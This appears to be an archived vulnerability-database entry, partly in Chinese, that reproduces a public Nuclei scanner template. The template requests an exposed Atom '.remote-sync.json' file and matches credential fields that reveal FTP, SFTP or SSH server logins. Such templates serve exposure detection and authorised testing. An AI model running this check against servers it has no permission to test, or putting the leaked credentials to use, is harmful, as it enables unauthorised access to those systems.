---
title: 'atom-sync-remote: Atom Synchronization Exposure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: atom sync remote
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/atom-sync-remote.yaml
biupoc_url: https://poc.biu.life/ti/YP_N9d6j012L02fmn23kNQ4FsFbcz2LS4kIPBCjoaA-ThvwuQdQDK8ptuoMzkxeiEOHmvyxYGVG4CHE0ghelpJH5ITI
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/atom-sync-remote.yaml
- https://s4e.io/tools/atom-exposure-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://atom.io/packages/remote-sync
---

# atom-sync-remote: Atom Synchronization Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YP_N9d6j012L02fmn23kNQ4FsFbcz2LS4kIPBCjoaA-ThvwuQdQDK8ptuoMzkxeiEOHmvyxYGVG4CHE0ghelpJH5ITI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：atom sync remote
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

It discloses username and password created by remote-sync for Atom, contains FTP and/or SCP/SFTP/SSH server details and credentials

## PoC

```yaml
id: atom-sync-remote

info:
  name: Atom Synchronization Exposure
  author: geeknik
  severity: high
  description: |
    It discloses username and password created by remote-sync for Atom, contains FTP and/or SCP/SFTP/SSH server details and credentials
  metadata:
    verified: true
    max-request: 1
  tags: atom,exposure,config,files,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/.remote-sync.json"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"hostname":'
          - '"username":'
        condition: and

      - type: word
        part: body
        words:
          - "passphrase"
          - "password"
        condition: or

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 490a004630440220743330b80c85cc0b1ec9c004d34f1d5244868ce19d720e822c137908dab7d999022058682e7278d881fc4eb7c70ff4f67ecfe5b8d8073f11f2dba3fbe072fe4a8403:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_atom-sync-remote-atom-synchronization-exposure.yaml`](../../pocs/2025/2025_atom-sync-remote-atom-synchronization-exposure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/atom-sync-remote.yaml
- https://s4e.io/tools/atom-exposure-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://atom.io/packages/remote-sync
